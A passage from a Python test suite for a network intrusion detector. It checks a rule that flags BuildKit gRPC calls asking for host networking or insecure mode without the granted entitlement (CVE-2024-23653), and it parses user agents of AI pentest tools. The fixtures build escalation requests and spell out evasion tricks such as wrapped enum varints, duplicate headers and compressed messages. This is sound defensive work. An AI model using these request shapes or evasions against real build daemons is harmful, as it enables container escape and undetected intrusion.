    check("exec: an FdMessage arm is not mistaken for an Init",
          hw.buildkit_exec_init(other)["init"] is False)


def _bk_check(method, payload, armory, build_id=BK_BUILD_ID,
              server="10.0.0.2:2375"):
    return hw.check_buildkit_gateway(method, payload, build_id, armory,
                                     server, flow_id="f")


def test_buildkit_correlation_fires():
    for ents, method, payload, want in (
            ((), hw.BUILDKIT_NEWCONTAINER,
             _bk_newcontainer(net=hw.NETMODE_HOST), "network.host"),
            ((b"security.insecure",), hw.BUILDKIT_NEWCONTAINER,
             _bk_newcontainer(net=hw.NETMODE_HOST), "network.host"),
            ((), hw.BUILDKIT_EXECPROCESS,
             _bk_exec(sec=hw.SECURITYMODE_INSECURE), "security.insecure"),
            ((b"network.host",), hw.BUILDKIT_EXECPROCESS,
             _bk_exec(sec=hw.SECURITYMODE_INSECURE), "security.insecure"),
    ):
        arm = hw.BuildkitArmory()
        _bk_check(hw.BUILDKIT_SOLVE, _bk_solve(ents), arm)
        out = _bk_check(method, payload, arm)
        label = method.rsplit(b"/", 1)[-1].decode()
        check(f"HTTP-108: {label} asking a mode granted {sorted(ents)} fires",
              [f.code for f in out] == ["HTTP-108"])
        check(f"HTTP-108: {label} names the missing entitlement",
              out and out[0].evidence["missing_entitlement"] == want)
        check(f"HTTP-108: {label} records what the Solve did grant",
              out and out[0].evidence["granted_entitlements"]
              == sorted(e.decode() for e in ents))
        check(f"HTTP-108: {label} carries the build id",
              out and out[0].evidence["build_id"] == BK_BUILD_ID.decode())
        check(f"HTTP-108: {label} carries the Solve ref, which is the "
              "build id",
              out and out[0].evidence["solve_ref"] == BK_BUILD_ID.decode())
        check(f"HTTP-108: {label} is critical and exact",
              out and out[0].severity == hw.CRITICAL
              and out[0].confidence == hw.EXACT)
        check(f"HTTP-108: {label} names the CVE",
              out and out[0].evidence["cve"] == "CVE-2024-23653")


def test_buildkit_correlation_silent():
    def arm_with(ents):
        a = hw.BuildkitArmory()
        _bk_check(hw.BUILDKIT_SOLVE, _bk_solve(ents), a)
        return a

    a = arm_with([b"network.host"])
    check("HTTP-108: NetMode HOST with network.host granted is silent",
          _bk_check(hw.BUILDKIT_NEWCONTAINER,
                    _bk_newcontainer(net=hw.NETMODE_HOST), a) == [])
    a = arm_with([b"security.insecure"])
    check("HTTP-108: INSECURE with security.insecure granted is silent",
          _bk_check(hw.BUILDKIT_EXECPROCESS,
                    _bk_exec(sec=hw.SECURITYMODE_INSECURE), a) == [])
    a = arm_with([])
    check("HTTP-108: NetMode NONE is not a host request",
          _bk_check(hw.BUILDKIT_NEWCONTAINER,
                    _bk_newcontainer(net=hw.NETMODE_NONE), a) == [])
    check("HTTP-108: NetMode UNSET is not a host request",
          _bk_check(hw.BUILDKIT_NEWCONTAINER,
                    _bk_newcontainer(net=hw.NETMODE_UNSET), a) == [])
    check("HTTP-108: an absent Network field is not a host request",
          _bk_check(hw.BUILDKIT_NEWCONTAINER, _bk_newcontainer(), a) == [])
    check("HTTP-108: SecurityMode SANDBOX is not a privilege request",
          _bk_check(hw.BUILDKIT_EXECPROCESS,
                    _bk_exec(sec=hw.SECURITYMODE_SANDBOX), a) == [])
    # SecurityMode has exactly two members, so there is no third legal
    # value - but the field is a varint and an attacker can put anything
    # in it. Go stores the raw number and compares it against
    # pb.SecurityMode_INSECURE, so only 1 is INSECURE. A truthiness test
    # here would report every out-of-range value as privileged.
    for bogus in (2, 3, 99, 255, 1 << 31, 1 << 32, (1 << 32) + 2):
        check(f"HTTP-108: SecurityMode {bogus} is not INSECURE, because "
              "the daemon compares against the enum constant",
              _bk_check(hw.BUILDKIT_EXECPROCESS,
                        _bk_exec(sec=bogus), a) == [])
    for bogus in (3, 99, 255, 1 << 31, 1 << 32, (1 << 32) + 3):
        check(f"HTTP-108: NetMode {bogus} is not HOST for the same reason",
              _bk_check(hw.BUILDKIT_NEWCONTAINER,
                        _bk_newcontainer(net=bogus), a) == [])
    # The other half of that: a proto3 enum is an int32, so a varint whose
    # low 32 bits are the enum value IS that enum value at the daemon. A
    # reader comparing the full varint would stay silent on a request the
    # daemon honours, which is an evasion route rather than a miss.
    for wrapped in ((1 << 32) + hw.SECURITYMODE_INSECURE,
                    (1 << 33) + hw.SECURITYMODE_INSECURE,
                    (1 << 63) + hw.SECURITYMODE_INSECURE):
        out = _bk_check(hw.BUILDKIT_EXECPROCESS, _bk_exec(sec=wrapped), a)
        check(f"HTTP-108: SecurityMode {wrapped} truncates to INSECURE and "
              "fires, as the daemon's int32 enum field does",
              [f.code for f in out] == ["HTTP-108"])
    for wrapped in ((1 << 32) + hw.NETMODE_HOST,
                    (1 << 33) + hw.NETMODE_HOST):
        out = _bk_check(hw.BUILDKIT_NEWCONTAINER,
                        _bk_newcontainer(net=wrapped), a)
        check(f"HTTP-108: NetMode {wrapped} truncates to HOST and fires",
              [f.code for f in out] == ["HTTP-108"])
    check("pb_enum: the sign bit makes an int32 negative",
          hw.pb_enum(1 << 31) == -(1 << 31))
    check("pb_enum: a value inside int32 is unchanged",
          hw.pb_enum(99) == 99 and hw.pb_enum(0) == 0)
    check("pb_enum: 2**32 + 1 is 1, which is what the daemon stores",
          hw.pb_enum((1 << 32) + 1) == 1)
    check("pb_enum: 2**32 is zero, which is the proto3 default",
          hw.pb_enum(1 << 32) == 0)
    check("pb_enum: None stays None", hw.pb_enum(None) is None)
    check("HTTP-108: an Exec with no Init arm is silent",
          _bk_check(hw.BUILDKIT_EXECPROCESS, _bk_exec(init=False), a) == [])

    # The whole point of the correlation: without the Solve, the grant set
    # is unknown, and unknown is not empty.
    check("HTTP-108: no Solve seen means no finding",
          _bk_check(hw.BUILDKIT_NEWCONTAINER,
                    _bk_newcontainer(net=hw.NETMODE_HOST),
                    hw.BuildkitArmory()) == [])
    check("HTTP-108: no Solve seen means no finding on the Exec leg",
          _bk_check(hw.BUILDKIT_EXECPROCESS,
                    _bk_exec(sec=hw.SECURITYMODE_INSECURE),
                    hw.BuildkitArmory()) == [])
    # A Solve for a different build id is not this build's grant set.
    a = arm_with([])
    check("HTTP-108: a different build id does not borrow the grant set",
          _bk_check(hw.BUILDKIT_NEWCONTAINER,
                    _bk_newcontainer(net=hw.NETMODE_HOST), a,
                    build_id=b"other-build") == [])
    check("HTTP-108: a different server does not borrow the grant set",
          _bk_check(hw.BUILDKIT_NEWCONTAINER,
                    _bk_newcontainer(net=hw.NETMODE_HOST), a,
                    server="10.9.9.9:2375") == [])
    check("HTTP-108: a gateway call with no build-id metadata is silent",
          _bk_check(hw.BUILDKIT_NEWCONTAINER,
                    _bk_newcontainer(net=hw.NETMODE_HOST), a,
                    build_id=None) == [])
    check("HTTP-108: no armory means no rule",
          _bk_check(hw.BUILDKIT_NEWCONTAINER,
                    _bk_newcontainer(net=hw.NETMODE_HOST), None) == [])
    check("HTTP-108: an unrelated gRPC method is not read",
          _bk_check(b"/moby.buildkit.v1.Control/Status",
                    _bk_newcontainer(net=hw.NETMODE_HOST), a) == [])
    # An undecodable gateway message: the daemon acted on nothing.
    check("HTTP-108: an unclean NewContainer is not reported",
          _bk_check(hw.BUILDKIT_NEWCONTAINER,
                    _bk_newcontainer(net=hw.NETMODE_HOST) + _pb_tag(1, 3),
                    a) == [])
    check("HTTP-108: an unclean Solve leaves the grant set unknown",
          _bk_check(hw.BUILDKIT_NEWCONTAINER,
                    _bk_newcontainer(net=hw.NETMODE_HOST),
                    arm_with_unclean()) == [])


def arm_with_unclean():
    a = hw.BuildkitArmory()
    hw.check_buildkit_gateway(hw.BUILDKIT_SOLVE,
                              _bk_solve([]) + _pb_tag(1, 3),
                              BK_BUILD_ID, a, "10.0.0.2:2375")
    return a


def test_buildkit_armory():
    a = hw.BuildkitArmory()
    hw.check_buildkit_gateway(hw.BUILDKIT_SOLVE, _bk_solve([b"network.host"]),
                              BK_BUILD_ID, a, "s")
    check("armory: grant recorded per (server, build id)",
          a.granted("s", BK_BUILD_ID) == frozenset({"network.host"}))
    check("armory: an unseen build id has an unknown grant set",
          a.granted("s", b"nope") is None)
    check("armory: solve ref recorded is the build id",
          a.solve_ref("s", BK_BUILD_ID) == BK_BUILD_ID.decode())
    # A re-sent Solve must not be able to shrink the recorded grants: that
    # would be a way to manufacture a finding on a legitimate build.
    hw.check_buildkit_gateway(hw.BUILDKIT_SOLVE, _bk_solve([]),
                              BK_BUILD_ID, a, "s")
    check("armory: a re-sent Solve keeps the union, never shrinks",
          a.granted("s", BK_BUILD_ID) == frozenset({"network.host"}))
    hw.check_buildkit_gateway(hw.BUILDKIT_SOLVE,
                              _bk_solve([b"security.insecure"]),
                              BK_BUILD_ID, a, "s")
    check("armory: a second Solve adds to the union",
          a.granted("s", BK_BUILD_ID)
          == frozenset({"network.host", "security.insecure"}))

    a.record_container("s", BK_BUILD_ID, "ctr1", hw.NETMODE_HOST)
    check("armory: container netmode recorded",
          a.container_netmode("s", BK_BUILD_ID, "ctr1") == hw.NETMODE_HOST)
    check("armory: unknown container is None",
          a.container_netmode("s", BK_BUILD_ID, "zzz") is None)
    check("armory: a container with no id is not recorded",
          a.container_netmode("s", BK_BUILD_ID, None) is None)

    small = hw.BuildkitArmory(limit=4)
    for i in range(12):
        info = hw.buildkit_solve_grants(_bk_solve([], ref=f"b{i}".encode()))
        hw.check_buildkit_gateway(hw.BUILDKIT_SOLVE,
                                  _bk_solve([], ref=f"b{i}".encode()),
                                  None, small, "s")
    check("armory: bounded, oldest entries evicted",
          len(small.grants) == 4)
    check("armory: the most recent build is the one kept",
          small.granted("s", b"b11") is not None)
    check("armory: the oldest build is gone",
          small.granted("s", b"b0") is None)

    # The build id is attacker-supplied, so it is bounded on the way in.
    long_id = b"x" * 4096
    hw.check_buildkit_gateway(hw.BUILDKIT_SOLVE,
                              _bk_solve([b"network.host"], ref=long_id),
                              None, a, "s")
    check("armory: an oversized build id is truncated consistently",
          a.granted("s", long_id) == frozenset({"network.host"}))
    check("armory: the truncated key is what is stored",
          all(len(k[1]) <= hw.BUILDKIT_BUILDID_MAX for k in a.grants))


def _bk_headers(path, build_id=BK_BUILD_ID, ctype=b"application/grpc"):
    blk = (_hpack_literal(b":method", b"POST")
           + _hpack_literal(b":scheme", b"http")
           + _hpack_literal(b":path", path)
           + _hpack_literal(b":authority", b"dockerd:2375")
           + _hpack_literal(b"content-type", ctype)
           + _hpack_literal(b"te", b"trailers"))
    if build_id is not None:
        blk += _hpack_literal(hw.BUILDKIT_BUILDID_HEADER, build_id)
    return blk


def test_buildkit_build_id_metadata():
    """Exactly one build-id header, because that is BuildKit's own test.

    buildid.FromIncomingContext returns the id only when md.Get finds
    exactly one value, and the empty string otherwise. A reader that took
    the first of two would attribute the call to a build the daemon never
    associated it with.
    """
    def conn():
        return hw.H2ConnectionState("f", synced=True,
                                    buildkit_armory=hw.BuildkitArmory(),
                                    server_key="10.0.0.2:2375")

    def feed_headers(st, sid, blk):
        return st.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                                   hw.FLAG_END_HEADERS, sid, blk)],
                       from_client=True, now=1.0)

    base = (_hpack_literal(b":method", b"POST")
            + _hpack_literal(b":scheme", b"http")
            + _hpack_literal(b":path", hw.BUILDKIT_SOLVE)
            + _hpack_literal(b"content-type", b"application/grpc"))

    st = conn()
    feed_headers(st, 1, base + _hpack_literal(
        hw.BUILDKIT_BUILDID_HEADER, BK_BUILD_ID))
    check("build id: one header is read",
          st.streams[1].build_id == BK_BUILD_ID)

    st = conn()
    feed_headers(st, 1, base
                 + _hpack_literal(hw.BUILDKIT_BUILDID_HEADER, BK_BUILD_ID)
                 + _hpack_literal(hw.BUILDKIT_BUILDID_HEADER, b"second"))
    check("build id: two headers leave it unset, as md.Get's len==1 test "
          "leaves the daemon with none",
          st.streams[1].build_id is None)

    st = conn()
    feed_headers(st, 1, base
                 + _hpack_literal(hw.BUILDKIT_BUILDID_HEADER, b"a")
                 + _hpack_literal(hw.BUILDKIT_BUILDID_HEADER, b"b")
                 + _hpack_literal(hw.BUILDKIT_BUILDID_HEADER, b"c"))
    check("build id: three headers likewise leave it unset",
          st.streams[1].build_id is None)

    st = conn()
    feed_headers(st, 1, base)
    check("build id: no header leaves it unset", st.streams[1].build_id is None)

    st = conn()
    feed_headers(st, 1, base + _hpack_literal(
        hw.BUILDKIT_BUILDID_HEADER, b""))
    check("build id: an empty value is not a build id",
          st.streams[1].build_id is None)

    st = conn()
    feed_headers(st, 1, base + _hpack_literal(
        hw.BUILDKIT_BUILDID_HEADER, b"  " + BK_BUILD_ID + b"\t"))
    check("build id: surrounding whitespace is stripped",
          st.streams[1].build_id == BK_BUILD_ID)

    # And the consequence end to end: a duplicated header cannot be used to
    # aim the rule at another build's grant set.
    arm = hw.BuildkitArmory()
    hw.check_buildkit_gateway(hw.BUILDKIT_SOLVE, _bk_solve([]), BK_BUILD_ID,
                              arm, "10.0.0.2:2375")
    st = hw.H2ConnectionState("f2", synced=True, buildkit_armory=arm,
                              server_key="10.0.0.2:2375")
    blk = (_hpack_literal(b":method", b"POST")
           + _hpack_literal(b":scheme", b"http")
           + _hpack_literal(b":path", hw.BUILDKIT_NEWCONTAINER)
           + _hpack_literal(b"content-type", b"application/grpc")
           + _hpack_literal(hw.BUILDKIT_BUILDID_HEADER, BK_BUILD_ID)
           + _hpack_literal(hw.BUILDKIT_BUILDID_HEADER, b"decoy"))
    feed_headers(st, 1, blk)
    out = st.feed([hw.H2Frame(0, hw.FRAME_DATA, 0, 1,
                              _grpc(_bk_newcontainer(net=hw.NETMODE_HOST)))],
                  from_client=True, now=2.0)
    check("build id: a duplicated header cannot aim the rule at a grant "
          "set the daemon never used", out == [])


def test_buildkit_h2c_data_sink():
    def conn(armory=None):
        return hw.H2ConnectionState(
            "f", synced=True,
            buildkit_armory=armory if armory is not None
            else hw.BuildkitArmory(),
            server_key="10.0.0.2:2375")

    def hdr(st, sid, path, **kw):
        blk = _bk_headers(path, **kw)
        return st.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                                   hw.FLAG_END_HEADERS, sid, blk)],
                       from_client=True, now=1.0)

    def data(st, sid, payload, flags=0):
        return st.feed([hw.H2Frame(len(payload), hw.FRAME_DATA, flags, sid,
                                   payload)], from_client=True, now=2.0)

    st = conn()
    hdr(st, 1, hw.BUILDKIT_SOLVE)
    check("sink: a BuildKit stream gets a buffer",
          st.streams[1].grpc_buf is not None
          and st.streams[1].grpc_method == hw.BUILDKIT_SOLVE)
    check("sink: the build id comes off the metadata header",
          st.streams[1].build_id == BK_BUILD_ID)
    data(st, 1, _grpc(_bk_solve([])))
    hdr(st, 3, hw.BUILDKIT_NEWCONTAINER)
    out = data(st, 3, _grpc(_bk_newcontainer(net=hw.NETMODE_HOST)))
    check("sink: end to end over h2c frames fires",
          [f.code for f in out] == ["HTTP-108"])

    # An ordinary gRPC stream must cost no buffering at all.
    st = conn()
    hdr(st, 1, b"/some.other.Service/Method")
    check("sink: a non-BuildKit gRPC stream gets no buffer",
          st.streams.get(1) is None or st.streams[1].grpc_buf is None)
    check("sink: DATA on an unbuffered stream is ignored",
          data(st, 1, _grpc(_bk_newcontainer(net=hw.NETMODE_HOST))) == [])
    check("sink: DATA on an unknown stream is ignored",
          data(st, 99, _grpc(b"x")) == [])

    # A message split across two DATA frames must still decode.
    st = conn()
    hdr(st, 1, hw.BUILDKIT_SOLVE)
    data(st, 1, _grpc(_bk_solve([])))
    hdr(st, 3, hw.BUILDKIT_NEWCONTAINER)
    whole = _grpc(_bk_newcontainer(net=hw.NETMODE_HOST))
    check("sink: the first half of a message yields nothing yet",
          data(st, 3, whole[:4]) == [])
    out = data(st, 3, whole[4:])
    check("sink: a message split across DATA frames still decodes",
          [f.code for f in out] == ["HTTP-108"])

    # Two messages in one DATA frame.
    st = conn()
    hdr(st, 1, hw.BUILDKIT_SOLVE)
    data(st, 1, _grpc(_bk_solve([])))
    hdr(st, 3, hw.BUILDKIT_EXECPROCESS)
    pair = (_grpc(_bk_exec(init=False))
            + _grpc(_bk_exec(sec=hw.SECURITYMODE_INSECURE)))
    out = data(st, 3, pair)
    check("sink: two messages in one DATA frame are both read",
          [f.code for f in out] == ["HTTP-108"])

    # DATA padding (RFC 9113 6.1).
    st = conn()
    hdr(st, 1, hw.BUILDKIT_SOLVE)
    body = _grpc(_bk_solve([]))
    data(st, 1, bytes([4]) + body + b"\x00" * 4, flags=hw.FLAG_PADDED)
    hdr(st, 3, hw.BUILDKIT_NEWCONTAINER)
    pb = _grpc(_bk_newcontainer(net=hw.NETMODE_HOST))
    out = data(st, 3, bytes([3]) + pb + b"\x00" * 3, flags=hw.FLAG_PADDED)
    check("sink: padded DATA frames are stripped before framing",
          [f.code for f in out] == ["HTTP-108"])
    # A pad length past the end of the frame is a connection error, and
    # must yield nothing. Python's negative slicing makes this a real trap:
    # with a 10-octet payload declaring 11 octets of padding, end is -1 and
    # data[1:-1] is eight octets of attacker bytes rather than empty.
    for pad, body, label in ((200, b"ab", "far past the end"),
                             (11, b"X" * 9, "one past the end"),
                             (9, b"X" * 9, "exactly the remainder"),
                             (10, b"X" * 9, "the whole frame")):
        frame = hw.H2Frame(len(body) + 1, hw.FRAME_DATA, hw.FLAG_PADDED, 1,
                           bytes([pad]) + body)
        check(f"strip_data_padding: a pad length {label} yields nothing, "
              "not a wrapped slice",
              hw.strip_data_padding(frame) == b"")
    # And one octet short of that, where the padding is legal.
    frame = hw.H2Frame(11, hw.FRAME_DATA, hw.FLAG_PADDED, 1,
                       bytes([8]) + b"XY" + b"\x00" * 8)
    check("strip_data_padding: legal padding leaves the application bytes",
          hw.strip_data_padding(frame) == b"XY")
    check("strip_data_padding: unpadded frame is returned whole",
          hw.strip_data_padding(hw.H2Frame(2, hw.FRAME_DATA, 0, 1, b"ab"))
          == b"ab")
    check("strip_data_padding: an empty padded frame yields nothing",
          hw.strip_data_padding(hw.H2Frame(0, hw.FRAME_DATA, hw.FLAG_PADDED,
                                           1, b"")) == b"")

    # A compressed message is skipped rather than guessed at.
    st = conn()
    hdr(st, 1, hw.BUILDKIT_SOLVE)
    data(st, 1, _grpc(_bk_solve([])))
    hdr(st, 3, hw.BUILDKIT_NEWCONTAINER)
    out = data(st, 3, _grpc(_bk_newcontainer(net=hw.NETMODE_HOST), flag=1))
    check("sink: a compressed message is skipped, a stated evasion route",
          out == [])

    # Buffer budget: exhausting it costs a detection, never invents one.
    st = conn()
    st.grpc_budget = 8
    hdr(st, 1, hw.BUILDKIT_SOLVE)
    data(st, 1, _grpc(_bk_solve([b"x" * 64])))
    check("sink: a payload past the budget saturates the stream",
          st.streams[1].grpc_saturated)
    check("sink: a saturated stream records no grant",
          st.buildkit_armory.granted("10.0.0.2:2375", BK_BUILD_ID) is None)
    hdr(st, 3, hw.BUILDKIT_NEWCONTAINER)
    check("sink: an unrecorded Solve leaves the gateway leg silent",
          data(st, 3, _grpc(_bk_newcontainer(net=hw.NETMODE_HOST))) == [])

    # The budget is returned as messages are consumed, so a long session
    # does not leak it away.
    st = conn()
    start = st.grpc_budget
    hdr(st, 1, hw.BUILDKIT_SOLVE)
    for _ in range(50):
        data(st, 1, _grpc(_bk_solve([])))
    check("sink: consumed bytes are returned to the budget",
          st.grpc_budget == start)

    # Bad gRPC framing stops the stream without reporting anything.
    st = conn()
    hdr(st, 1, hw.BUILDKIT_NEWCONTAINER)
    out = data(st, 1, b"\x07" + (3).to_bytes(4, "big") + b"abc")
    check("sink: a bad compressed flag stops the stream quietly", out == [])
    check("sink: the stream is marked saturated after a framing defect",
          st.streams[1].grpc_saturated)
    check("sink: the budget is returned when a stream is abandoned",
          st.grpc_budget == hw.BUILDKIT_BUFFER_BUDGET)

    # A BuildKit path on a stream that is not gRPC is not a gRPC stream.
    st = conn()
    hdr(st, 1, hw.BUILDKIT_SOLVE, ctype=b"text/plain")
    check("sink: a BuildKit path without a gRPC content-type gets no buffer",
          st.streams.get(1) is None or st.streams[1].grpc_buf is None)
    # Server-direction DATA is not a request.
    st = conn()
    hdr(st, 1, hw.BUILDKIT_SOLVE)
    data(st, 1, _grpc(_bk_solve([])))
    st2sid = 3
    hdr(st, st2sid, hw.BUILDKIT_NEWCONTAINER)
    out = st.feed([hw.H2Frame(0, hw.FRAME_DATA, 0, st2sid,
                              _grpc(_bk_newcontainer(net=hw.NETMODE_HOST)))],
                  from_client=False, now=3.0)
    check("sink: server-direction DATA is not read as a request",
          "HTTP-108" not in codes(out))


def test_buildkit_h2c_upgrade_ordering():
    """The client preface arrives AFTER the 101, not before.

    This is the ordering a real `POST /grpc` upgrade uses and the one a
    captured buildx session showed: the client sends the upgrade request,
    the server answers 101 Switching Protocols, and only THEN does the
    client send the HTTP/2 connection preface followed by its frames.
    Code that strips the preface when the 101 is seen strips an empty
    buffer, leaving "PRI * HTTP/2.0" at the head of the frame parser where
    it reads as a bogus frame and every real client frame is lost. Every
    other h2c test in this suite uses the prior-knowledge ordering, so
    this is the one that covers the upgrade path.
    """
    def hdr_block(path, build_id=None):
        blk = (_hpack_literal(b":method", b"POST")
               + _hpack_literal(b":scheme", b"http")
               + _hpack_literal(b":path", path)
               + _hpack_literal(b":authority", b"dockerd:2375")
               + _hpack_literal(b"content-type", b"application/grpc")
               + _hpack_literal(b"te", b"trailers"))
        if build_id is not None:
            blk += _hpack_literal(hw.BUILDKIT_BUILDID_HEADER, build_id)
        return blk

    w = hw.HttpWatch()
    c, s, port = "10.0.0.9", "10.0.0.2", 2375
    # 1. client upgrade request
    w.feed("u", c, s, port,
           b"POST /grpc HTTP/1.1\r\nHost: d\r\n"
           b"Connection: Upgrade\r\nUpgrade: h2c\r\n\r\n", True, now=1.0)
    # 2. server 101
    w.feed("u", c, s, port,
           b"HTTP/1.1 101 Switching Protocols\r\nConnection: Upgrade\r\n"
           b"Upgrade: h2c\r\n\r\n", False, now=1.0)
    # 3. NOW the client sends preface + SETTINGS + the Solve (no build-id
    #    header on the Solve, as on real traffic; its Ref is the build id)
    solve = _grpc(_bk_solve([], ref=BK_BUILD_ID))
    w.feed("u", c, s, port,
           hw.H2_PREFACE + _h2_frame_bytes(hw.FRAME_SETTINGS, 0, 0, b"")
           + _h2_frame_bytes(hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 1,
                             hdr_block(hw.BUILDKIT_SOLVE))
           + _h2_frame_bytes(hw.FRAME_DATA, 0, 1, solve), True, now=1.0)
    # 4. the gateway leg, tagged with the build id, asks for NetMode HOST
    out = w.feed("u", c, s, port,
                 _h2_frame_bytes(hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 3,
                                 hdr_block(hw.BUILDKIT_NEWCONTAINER,
                                           BK_BUILD_ID))
                 + _h2_frame_bytes(hw.FRAME_DATA, 0, 3,
                                   _grpc(_bk_newcontainer(
                                       net=hw.NETMODE_HOST))), True, now=2.0)
    check("HTTP-108 upgrade: preface after the 101 still parses, and the "
          "correlation fires end to end", "HTTP-108" in codes(out))

    # The same ordering, split so the preface lands in its own segment -
    # the frame feeder must hold a partial preface rather than parse it.
    w2 = hw.HttpWatch()
    w2.feed("v", c, s, port,
            b"POST /grpc HTTP/1.1\r\nHost: d\r\nConnection: Upgrade\r\n"
            b"Upgrade: h2c\r\n\r\n", True, now=1.0)
    w2.feed("v", c, s, port,
            b"HTTP/1.1 101 Switching Protocols\r\nUpgrade: h2c\r\n"
            b"Connection: Upgrade\r\n\r\n", False, now=1.0)
    w2.feed("v", c, s, port, hw.H2_PREFACE[:10], True, now=1.0)
    w2.feed("v", c, s, port, hw.H2_PREFACE[10:]
            + _h2_frame_bytes(hw.FRAME_SETTINGS, 0, 0, b""), True, now=1.0)
    w2.feed("v", c, s, port,
            _h2_frame_bytes(hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 1,
                            hdr_block(hw.BUILDKIT_SOLVE))
            + _h2_frame_bytes(hw.FRAME_DATA, 0, 1, solve), True, now=1.0)
    out = w2.feed("v", c, s, port,
                  _h2_frame_bytes(hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 3,
                                  hdr_block(hw.BUILDKIT_NEWCONTAINER,
                                            BK_BUILD_ID))
                  + _h2_frame_bytes(hw.FRAME_DATA, 0, 3,
                                    _grpc(_bk_newcontainer(
                                        net=hw.NETMODE_HOST))), True, now=2.0)
    check("HTTP-108 upgrade: a preface split across segments is held, not "
          "mis-parsed", "HTTP-108" in codes(out))


def test_buildkit_solve_has_no_build_id_header():
    """The Solve is keyed on its Ref, because it carries no build-id header.

    On real traffic buildx tags only the LLBBridge calls with the build-id
    metadata; Control/Solve has none, and its Ref is the join key (the same
    value client/build.go hands the gateway client). So a Solve fed with no
    build_id must still seed the armory under its Ref, and a gateway leg
    whose header equals that Ref must correlate.
    """
    a = hw.BuildkitArmory()
    # Solve: no build_id argument at all, Ref carries the id
    hw.check_buildkit_gateway(hw.BUILDKIT_SOLVE,
                              _bk_solve([], ref=b"build-xyz"),
                              None, a, "10.0.0.2:2375")
    check("HTTP-108: a header-less Solve is recorded under its Ref",
          a.granted("10.0.0.2:2375", b"build-xyz") == frozenset())
    out = hw.check_buildkit_gateway(
        hw.BUILDKIT_NEWCONTAINER, _bk_newcontainer(net=hw.NETMODE_HOST),
        b"build-xyz", a, "10.0.0.2:2375", flow_id="f")
    check("HTTP-108: the gateway leg correlates to that Ref by its header",
          [f.code for f in out] == ["HTTP-108"])
    # A Solve with an empty Ref seeds nothing: there is no id to key on.
    a2 = hw.BuildkitArmory()
    hw.check_buildkit_gateway(hw.BUILDKIT_SOLVE, _bk_solve([], ref=b""),
                              None, a2, "10.0.0.2:2375")
    check("HTTP-108: a Solve with an empty Ref records no grant",
          not a2.grants)


def test_buildkit_end_to_end():
    def feed(w, sid, path, payload, now, build_id=BK_BUILD_ID):
        blk = _bk_headers(path, build_id=build_id)
        wire = (_h2_frame_bytes(hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, sid,
                                blk)
                + _h2_frame_bytes(hw.FRAME_DATA, 0, sid, _grpc(payload)))
        return w.feed("bk", "10.0.0.9", "10.0.0.2", 2375, wire, True, now=now)

    w = hw.HttpWatch()
    w.feed("bk", "10.0.0.9", "10.0.0.2", 2375, hw.H2_PREFACE, True, now=1.0)
    feed(w, 1, hw.BUILDKIT_SOLVE, _bk_solve([]), 1.0)
    out = feed(w, 3, hw.BUILDKIT_NEWCONTAINER,
               _bk_newcontainer(net=hw.NETMODE_HOST), 2.0)
    check("HTTP-108 e2e: fires through the analyzer over h2c",
          "HTTP-108" in codes(out))
    hits = [f for f in out if f.code == "HTTP-108"]
    check("HTTP-108 e2e: transport recorded as h2c",
          hits and hits[0].evidence["transport"] == "h2c")

    # The armory is per-analyzer, so a reconnect inside one build keeps the
    # grant: buildx issues Solve and the gateway calls on one connection,
    # but losing the grant on a reconnect would silence the rule.
    w2 = hw.HttpWatch()
    w2.feed("c1", "10.0.0.9", "10.0.0.2", 2375, hw.H2_PREFACE, True, now=1.0)
    blk = _bk_headers(hw.BUILDKIT_SOLVE)
    w2.feed("c1", "10.0.0.9", "10.0.0.2", 2375,
            _h2_frame_bytes(hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 1, blk)
            + _h2_frame_bytes(hw.FRAME_DATA, 0, 1, _grpc(_bk_solve([]))),
            True, now=1.0)
    w2.feed("c2", "10.0.0.9", "10.0.0.2", 2375, hw.H2_PREFACE, True, now=2.0)
    blk = _bk_headers(hw.BUILDKIT_NEWCONTAINER)
    out = w2.feed("c2", "10.0.0.9", "10.0.0.2", 2375,
                  _h2_frame_bytes(hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 1,
                                  blk)
                  + _h2_frame_bytes(hw.FRAME_DATA, 0, 1,
                                    _grpc(_bk_newcontainer(
                                        net=hw.NETMODE_HOST))),
                  True, now=2.0)
    check("HTTP-108 e2e: the grant survives a reconnect inside one build",
          "HTTP-108" in codes(out))

    check("HTTP-108: catalogued against CVE-2024-23653",
          hw.FINDING_REGISTRY["HTTP-108"].cves == ("CVE-2024-23653",))
    check("HTTP-108: tier F",
          hw.FINDING_REGISTRY["HTTP-108"].tier == "F")
    check("HTTP-108: is an attack-class code, so it dedups per pair",
          "HTTP-108" in hw.ATTACK_CODES)


# ---------------------------------------------------------------------------
# Tier T: AI pentest-framework tool markers (HTTP-109..112)
# ---------------------------------------------------------------------------

def _tt_req(ua=None, target=b"/", extra=b""):
    hdr = b"GET " + target + b" HTTP/1.1\r\nHost: v\r\n"
    if ua is not None:
        hdr += b"User-Agent: " + ua + b"\r\n"
    hdr += extra + b"\r\n"
    return hdr


def _tt_feed(ua=None, target=b"/", extra=b"", src="10.0.0.9", dst="10.0.0.2",
             port=80, cfg=None, now=1.0, flow=None):
    w = hw.HttpWatch(cfg=cfg) if cfg is not None else hw.HttpWatch()
    flow = flow or f"tt{now}{target}{ua}"
    return w.feed(flow, src, dst, port, _tt_req(ua, target, extra), True,
                  now=now)


def _tt_codes(out):
    return [f.code for f in out if f.code in hw.TOOL_MARKER_CODES]


def test_tier_t_ua_parser():
    # Product names in order, comment elements split on ';'.
    prods, comments = hw.parse_user_agent(
        b"Mozilla/5.0 (compatible; CyberStrikeAI-WebShell/1.0)")
    check("ua parser: first product is Mozilla", prods[0] == b"Mozilla")
    check("ua parser: comment elements split on ';'",
          comments == [b"compatible", b"CyberStrikeAI-WebShell/1.0"])
    prods, comments = hw.parse_user_agent(b"artex-enrich/1.0")
    check("ua parser: bare product name before the slash",
          prods == [b"artex-enrich"] and comments == [])
    prods, _ = hw.parse_user_agent(
        b"HexStrike-HTTP-Framework/1.0 (Advanced Security Testing)")
    check("ua parser: hyphenated product name kept whole",
          prods[0] == b"HexStrike-HTTP-Framework")
    # Nested and escaped comments do not break the walk.
    prods, comments = hw.parse_user_agent(rb"x/1 (a (b) c; d\;e) y/2")
